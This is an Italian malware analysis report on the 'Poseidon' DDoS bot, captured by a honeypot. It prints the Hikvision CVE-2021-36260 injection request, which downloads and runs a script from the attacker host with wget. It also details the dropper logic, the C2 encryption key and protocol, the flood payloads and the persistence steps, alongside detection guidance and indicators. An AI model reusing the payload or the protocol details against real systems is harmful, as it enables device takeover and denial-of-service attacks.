# 19 — Bot DDoS `Poseidon` (cattura del 2026-12-09)

Analisi statica di sette binari (uno per architettura) e dello script che li scarica. La parte crittografica è stata verificata emulando la funzione di cifratura del binario `x86_64`. Nessun indirizzo è stato contattato.

## 1. Cattura

| Ora (UTC) | Evento |
|---|---|
| `04:31:57` | `2.26.252[.]209` invia al servizio HTTP dell'honeypot `PUT /SDK/webLanguage` con corpo `<?xml version="1.0" encoding="UTF-8"?><language>$(cd /tmp;wget hxxp://2.26.252[.]209:8000/p.sh -O p.sh;sh p.sh)</language>` |
| `04:31:58`–`04:32:03` | l'honeypot legge `p.sh` e scarica i sette binari elencati nello script (prima cattura reale con la lettura degli script scaricati) |
| `12:40:56` | stessa richiesta dallo stesso indirizzo; campioni già presenti |

La richiesta è l'iniezione di comandi nel campo `<language>` dei dispositivi Hikvision (CVE-2021-36260): la telecamera esegue il contenuto di `$(...)`. L'indirizzo che sferra l'attacco coincide con quello che ospita script, binari e server C2.

## 2. Script `p.sh` ([p_b51215d1.sh](p_b51215d1.sh))

SHA-256 `b51215d1d2756be738c1203f709a239208f59cda0e502a8452fa3bcb560002fa`, 567 byte.

1. sceglie il nome del binario da `uname -m`: `aarch64`/`arm64` → `bot_aarch64`; `armv7*`/`armv6*` → `bot_armv7l`; altri `arm*` → `bot_armv5l`; `mipsel*` → `bot_mipsel`; `mips*` → `bot_mips`; `i386`…`i686` → `bot_x86`; tutto il resto → `bot_x86_64`;
2. entra in `/tmp` (poi `/var/tmp`, poi `/`);
3. scarica da `hxxp://2.26.252[.]209:8000/<nome>` con `wget`, poi `busybox wget`, poi `curl`;
4. `chmod 755` e lancio in background.

Sorgente C ricostruito (Ghidra, `x86_64`): [decompiled/bot_x86_64_7c1e5f20.c](decompiled/bot_x86_64_7c1e5f20.c); stringhe: [stringhe/](stringhe/bot_x86_64_stringhe.txt).

## 3. Binari

Tutti: ELF statici in C con tabella dei simboli e informazioni di debug (non rimossi). I nomi dei thread di attacco (`*_flood_thread`) compaiono nei simboli. Il binario `x86_64` usa musl; `bot_mipsel` è un caso a parte, vedi sotto.

| Nome servito | Formato reale | Dimensione | SHA-256 |
|---|---|---|---|
| x86_64 | x86-64, static-pie | 118896 | `7c1e5f20180a736bcf269bb32e39f5a6c6dee8b870e440de3bb8be019eafe413` |
| x86 | i386, static-pie | 122592 | `83c0d55cd973250c9b34cf80bde856fbc69855b9db71497c9bf56c8b8a62419e` |
| aarch64 | AArch64, static-pie | 226160 | `d28e49bf58c3e7b01eb301af02249e67d7bf2f547f18f55ce4bf8c099ab72049` |
| armv7l | ARM EABI5 | 118944 | `05a249b00088ba605f7fee1014cd9279f480ebc2dccff317e95ebc65b84fce57` |
| armv5l | ARM EABI5 | 134732 | `c45640d98c958b0d5b477d38bb2f69881a7c7aed027e61258e0d38383f9de5d2` |
| mips | MIPS32 big-endian | 170224 | `6f6bfaf2be599fd171597e61462cf4dfe4f2b87966539ce305e135045cccb6aa` |
| mipsel | **x86-64, glibc** (non MIPS) | 1154648 | `7bbcbe804ba4abd1504ecae9579a5c5b708d4a7144fe79684cc2137f8efb8260` |

**`bot_mipsel` non è un binario MIPS**: è un ELF x86-64 collegato staticamente a glibc (1,1 MB). Su un dispositivo MIPS little-endian non parte. Contiene però la stessa chiave e gli stessi metodi.

In sei binari la chiave, il nonce, l'indirizzo del C2 e i nomi dei servizi sono stringhe contigue. Nel binario `x86` la chiave è spezzata in costanti immediate (i frammenti `Pose`, `idon`, `Cust`, `omCh`, `Key2`, `026S` sono presenti), per cui una ricerca della stringa intera non lo trova.

## 4. Protocollo C2

**Indirizzo.** `2.26.252[.]209`, scritto nel binario in chiaro. Il bot ruota le porte `5558`, `6969`, `7898` (un tentativo per porta, in ordine). Se la connessione fallisce riprova dopo 2 secondi.

**Sessione.** Dopo la connessione il bot invia un solo messaggio cifrato con l'architettura (`uname -m`, da 1 a 61 caratteri più `\n`) e attende un comando (fino a 1023 byte). Elaborato il comando chiude la connessione e si ricollega dopo una breve pausa.

**Cifratura.** Verificata per il primo strato; il secondo è letto dal disassemblato.

| Elemento | Valore |
|---|---|
| Primo strato | ChaCha20 con contatore iniziale `1`, chiave di 32 byte `PoseidonCustomChachaKey2026Secur` (`506f736569646f6e437573746f6d4368616368614b6579323032365365637572`), nonce di 12 byte `PoseidonNonc` (`506f736569646f6e4e6f6e63`) |
| Costante | **`expand 3-tbyte k`** invece di `expand 32-byte k`: un ChaCha20 standard non decifra il traffico. Con la costante modificata l'emulazione della funzione del bot coincide con un'implementazione di riferimento; con quella standard no |
| Secondo strato | `b[0] ^= 0x50`; per `i ≥ 1`: invio `b[i] = ((b[i] ^ (chiave[i & 31] + i)) + 3·i) mod 256`, ricezione l'inverso `b[i] = (chiave[i & 31] + i) ^ (b[i] − 3·i)`. In invio si applica dopo ChaCha20, in ricezione prima |

**Comandi** (testo in chiaro dopo la decifratura):

| Comando | Effetto |
|---|---|
| `<id> <metodo> <bersaglio> <porta> <durata>` | avvia un attacco (`sscanf "%d %s %s %s %d"`); la porta passa per `atoi`, `0` o assente seleziona la porta predefinita del metodo; la durata è in secondi |
| `STOP` | ferma l'attacco in corso |
| `UPDATE <url>` | legge il proprio percorso da `/proc/self/exe`, esegue `curl -s -o <percorso> <url> \|\| wget -q -O <percorso> <url>`, `chmod 0755` e `execl` del nuovo file |

Un attacco alla volta: ogni nuovo `<id>` sostituisce il precedente. Un thread termina quando il tempo scade o l'`id` non è più quello corrente.

## 5. Metodi di attacco

Tutti i metodi usano socket normali, non raw, quindi non richiedono root e l'indirizzo sorgente è quello del dispositivo. La dimensione dei pacchetti è dedotta dal disassemblato.

| Metodo | Trasporto | Porta predefinita | Contenuto |
|---|---|---|---|
| `udp` | UDP | 443 | 1024 byte |
| `udpbypass` | UDP | 443 | 1400 byte |
| `pps-flood` | UDP | quella ricevuta | 64 byte |
| `tcp` | TCP | 443 | connessioni ripetute, con `TCP_NODELAY` |
| `tcpbypass` | TCP | 443 | 1200 byte |
| `priv-flood` | TCP | 443 | 1500 byte |
| `mix-flood` | TCP e UDP | 443 | 1024 byte e un pacchetto breve |
| `fivem` | TCP | 30120 | richiesta in stile FiveM contenente `connect\n` e `FF FF FF FF` |
| `rust` | UDP | 28015 | 17 byte: `00 FF FF 00 FE FE FE FE FD FD FD FD 12 34 56 78` seguiti da `05` |
| `raknet` | UDP | 19132 | 33 byte: il marcatore offline di RakNet `00 FF FF 00 FE FE FE FE FD FD FD FD 12 34 56 78`, poi `01` e zeri |
| `ts3` | UDP | 9987 | 12 byte: `01 02 03 04` più `TS3init` |
| `fortnite` | UDP | 9000 | pacchetti brevi |
| `roblox` | UDP | 443 | pacchetti brevi |
| `discord` | UDP | quella ricevuta | 120 byte |

## 6. Persistenza (`install_persistence`)

1. crea `/usr/local/lib/.sys-cache/system-net-d` copiando `/proc/self/exe`;
2. aggiunge alla crontab `@reboot <percorso> >/dev/null 2>&1`;
3. scrive `/etc/systemd/system/system-net-d.service` (`Description=System Network Cache Daemon`, `Restart=always`, `RestartSec=5`, `WantedBy=multi-user.target`), poi `systemctl daemon-reload`, `enable`, `start`.

## 7. Rilevamento

| Dove | Cosa cercare |
|---|---|
| Rete (ingresso) | `PUT /SDK/webLanguage` con `$(` nel corpo |
| Rete (uscita) | connessioni TCP da dispositivi IoT verso `2.26.252[.]209` (porte `5558`, `6969`, `7898`, `8000`) |
| Host | `/usr/local/lib/.sys-cache/`, `/etc/systemd/system/system-net-d.service`, riga `@reboot` in crontab |
| File | regola [`yara/poseidon_spider_rupy_ldcfg.yar`](../../../../yara/poseidon_spider_rupy_ldcfg.yar) (`Poseidon_DDoS_Bot`) |

Chi ha una telecamera Hikvision con firmware precedente alla correzione del 2021 deve aggiornarla e non esporla.

## 8. Indicatori

| Tipo | Valore | Ruolo |
|---|---|---|
| IPv4 | `2.26.252[.]209` | attaccante, staging (`8000/tcp`) e C2 (`5558`, `6969`, `7898`) |
| URL | `hxxp://2.26.252[.]209:8000/p.sh` e `/bot_<arch>` | staging |
| Chiave | `PoseidonCustomChachaKey2026Secur` | cifratura C2 |
| File | `/usr/local/lib/.sys-cache/system-net-d`, `system-net-d.service` | persistenza |

## 9. Limiti

- Analisi statica; l'emulazione riguarda solo la funzione ChaCha20 del binario `x86_64`. Il secondo strato è ricavato dal disassemblato e non è stato provato su traffico reale.
- Le architetture diverse da `x86_64` sono state confrontate per stringhe e simboli, non disassemblate.
- Il formato dei pacchetti dei metodi `fortnite`, `roblox`, `discord` e `mix-flood` non è stato ricostruito byte per byte; le dimensioni sono stime dal disassemblato.
- Il C2 non è stato contattato: non si sa cosa risponda né quali bersagli riceva.
